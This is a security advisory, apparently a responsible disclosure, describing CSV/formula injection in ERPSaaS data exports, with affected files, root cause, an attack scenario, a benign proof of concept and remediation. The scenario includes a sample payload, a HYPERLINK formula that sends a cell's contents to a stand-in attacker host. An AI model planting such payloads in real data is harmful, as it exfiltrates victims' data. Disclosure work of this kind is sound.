# ERPSaaS — CSV / Formula Injection in Data Exports

## Summary
ERPSaaS (`andrewdwallo/erpsaas`), a self-hosted Laravel + Filament accounting/ERP
platform, writes user-controlled text fields (e.g. client name, invoice/order number)
into CSV exports **without neutralizing spreadsheet formula metacharacters**
(`=`, `+`, `-`, `@`, and tab/CR variants). No formula-escaping formatter is applied
anywhere in the application or its CSV writer. A low-privileged company member can set
such a field to a formula payload; when a higher-privileged user (e.g. a company
owner/admin) exports the data and opens the resulting file in a spreadsheet
application, the formula is interpreted in **their** context. This is a classic
CSV/formula injection (CWE-1236) and can lead to data exfiltration or, via DDE/legacy
formula features, command execution on the victim's host, subject to the spreadsheet's
warning prompts.

## Affected software
- **Product:** ERPSaaS (`andrewdwallo/erpsaas`)
- **Confirmed version:** v3.47.0 (latest release, 2026-03-05)
- **Vulnerable components:**
  - `app/Filament/Exports/Accounting/InvoiceExporter.php` (exports `client.name`,
    `invoice_number`, `order_number`, …)
  - `app/Filament/Exports/Accounting/BillExporter.php`
  - `app/Filament/Exports/Accounting/EstimateExporter.php`
  - `app/Services/ExportService.php` (report CSV export; `league/csv` `Writer`)
- **Stack:** PHP ≥ 8.2, Laravel, Filament v3 (filament/filament v3.3.37), league/csv

## Classification
- **Type (CWE):** CWE-1236 — Improper Neutralization of Formula Elements in a CSV File
- **Impact:** Formula execution in a victim's spreadsheet (data exfiltration; potential
  command execution via DDE / legacy functions, gated by the spreadsheet's prompts)
- **CVSS 3.1 (proposed):** `AV:N/AC:L/PR:L/UI:R/S:U/C:L/I:L/A:N` ≈ **4.6** (Medium-low).
  Higher if the environment permits DDE/command execution without effective prompts.

## Root cause (code-confirmed)
1. **User-controlled text flows into export cells unescaped.** Filament `ExportColumn`
   values are written verbatim. Example (`InvoiceExporter::getColumns()`):
   ```php
   ExportColumn::make('invoice_number'),
   ExportColumn::make('client.name'),
   ExportColumn::make('order_number'),
   ```
   `client.name`, `invoice_number`, and `order_number` are free-text values entered
   through the application UI by company members.
2. **No formula neutralization.** There is no `League\Csv\EscapeFormula` formatter (or
   equivalent leading-character escaping) applied in ERPSaaS or its CSV writer — a
   repository-wide search for any formula-escaping logic returns nothing. Both the
   Filament exporter pipeline and `ExportService` (`League\Csv\Writer`) emit the raw
   cell value. A value beginning with `=`, `+`, `-`, `@`, or a tab/CR is stored and
   exported as-is.

## Attacker / victim scenario
ERPSaaS companies support multiple members with roles (`AddCompanyEmployee` /
`InviteCompanyEmployee`, each taking a `$role`). A lower-trust member:
1. Creates or edits a record setting a text field to a payload, e.g. a client named
   `=HYPERLINK("http://attacker.example/?"&A1,"open")` or a DDE/formula payload.
2. A company owner/admin later exports invoices (or a report) to CSV and opens it in
   Excel/LibreOffice. The formula is evaluated in the admin's session — enabling
   data exfiltration to an attacker URL or, where DDE/legacy execution is permitted,
   command execution on the admin's machine.

This crosses a privilege boundary within the tenant (member → admin), so it is not
self-inflicted. The per-company data scoping (`CurrentCompanyScope`) is intact and is
not bypassed; the issue is the unescaped export content.

## Proof of Concept (benign)
Set a client name to a harmless, clearly-interpreted formula such as `=1+1`
(or `=HYPERLINK("http://127.0.0.1/","poc")`), export invoices, and open the CSV: the
cell shows the evaluated result (`2`) instead of the literal text, demonstrating that
the field is treated as a formula. No destructive payload or OS command is used.

## Validation status
- **Code analysis: confirmed.** User-controlled fields are exported and no
  formula-escaping is applied anywhere in the codebase or CSV writer.
- **Dynamic: optional.** The benign `=1+1` check above confirms interpretation in a
  spreadsheet; command-execution impact depends on the victim's spreadsheet settings
  (DDE/prompts) and is not required to establish the vulnerability.

## Remediation
- Apply `League\Csv\EscapeFormula` (or prefix at-risk cells with a leading `'`/space)
  to all CSV output, for both the Filament exporters and `ExportService`.
- Alternatively/additionally, reject or neutralize leading formula metacharacters on
  input for fields that will be exported.

## Related / novelty
- ERPSaaS has **0 GitHub Security Advisories**; its only NVD entry is
  **CVE-2026-135289** (stored XSS) — a different class/component. No CSV/formula
  injection issue is previously reported for ERPSaaS.
- Direct precedent in a sibling product: **CVE-2020-22390** (Akaunting) — "CSV
  injection in the Item name field, export" — confirming this class is tracked as a
  CVE for accounting applications.

## Credits
Independent security research (responsible disclosure).
